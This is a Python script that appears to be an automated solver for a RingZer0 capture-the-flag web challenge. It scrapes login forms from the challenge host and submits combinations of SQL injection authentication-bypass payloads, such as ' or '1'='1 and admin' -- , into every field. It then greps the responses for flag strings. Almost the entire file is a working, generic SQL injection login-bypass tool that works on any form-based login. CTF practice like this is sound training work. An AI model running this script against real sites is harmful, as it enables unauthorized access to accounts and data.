#!/usr/bin/env python3
import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request
from html.parser import HTMLParser

BASE = "http://challenges.ringzer0ctf.com:10001/"
TIMEOUT = 10


class FormParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.forms = []
        self.cur = None

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form":
            self.cur = {
                "action": attrs.get("action", ""),
                "method": attrs.get("method", "get").lower(),
                "inputs": [],
            }
        elif self.cur is not None and tag in ("input", "button", "textarea", "select"):
            self.cur["inputs"].append(attrs)

    def handle_endtag(self, tag):
        if tag == "form" and self.cur is not None:
            self.forms.append(self.cur)
            self.cur = None


jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def fetch(url, data=None):
    body = None
    headers = {"User-Agent": "codex-ctf-solver/1.0"}
    if data is not None:
        body = urllib.parse.urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=body, headers=headers)
    with opener.open(req, timeout=TIMEOUT) as resp:
        raw = resp.read()
        text = raw.decode(resp.headers.get_content_charset() or "utf-8", "replace")
        return resp.status, resp.geturl(), text


def summarize(label, status, url, text):
    print(f"[{label}] status={status} url={url} len={len(text)}")
    for pat in [
        r"FLAG\{[^}]+\}",
        r"RINGZER0\{[^}]+\}",
        r"FLAG-[A-Za-z0-9_{}-]+",
        r"[A-Z0-9_]+\{[^}]{4,}\}",
    ]:
        for m in re.findall(pat, text, re.I):
            print("FLAG_CANDIDATE", m)
    print("snippet:", re.sub(r"\s+", " ", text[:700]))


status, url, text = fetch(BASE)
summarize("GET /", status, url, text)
parser = FormParser()
parser.feed(text)
print("forms=", parser.forms)

payloads = [
    "' or '1'='1",
    "' OR '1'='1' -- ",
    "admin' -- ",
    "admin' #",
    "' or 1=1-- -",
    "' or 1=1#",
    '" or "1"="1',
    "admin",
]
users = ["admin", "admin' -- ", "' or '1'='1", "' or 1=1-- -"]
passes = ["admin", "password", "x", "' or '1'='1", "' or 1=1-- -"]

if not parser.forms:
    print("NO_FORMS")
    sys.exit(0)

for i, form in enumerate(parser.forms):
    action = urllib.parse.urljoin(BASE, form["action"] or "/")
    method = form["method"]
    names = [inp.get("name") for inp in form["inputs"] if inp.get("name")]
    print(f"FORM {i}: method={method} action={action} names={names}")
    attempts = []
    for u in users:
        for p in passes:
            data = {}
            for name in names:
                lname = name.lower()
                if "user" in lname or "login" in lname or name in ("u", "username"):
                    data[name] = u
                elif "pass" in lname or name in ("p", "password"):
                    data[name] = p
                elif "submit" in lname:
                    data[name] = "Submit"
                else:
                    data[name] = payloads[0]
            attempts.append((f"u={u!r} p={p!r}", data))
    for name in names:
        for pl in payloads:
            data = {n: "x" for n in names}
            data[name] = pl
            attempts.append((f"{name}={pl!r}", data))
    seen = set()
    for label, data in attempts:
        key = tuple(sorted(data.items()))
        if key in seen:
            continue
        seen.add(key)
        target = action
        post_data = data if method == "post" else None
        if method != "post":
            target += ("&" if "?" in target else "?") + urllib.parse.urlencode(data)
        try:
            st, final_url, body = fetch(target, post_data)
        except Exception as exc:
            print(f"[TRY {label}] ERROR {exc}")
            continue
        interesting = re.search(r"flag|congrat|welcome|success|RINGZER0|FLAG\{|password|logged", body, re.I)
        if interesting or st >= 500 or body != text:
            summarize(f"TRY {label} data={data}", st, final_url, body)
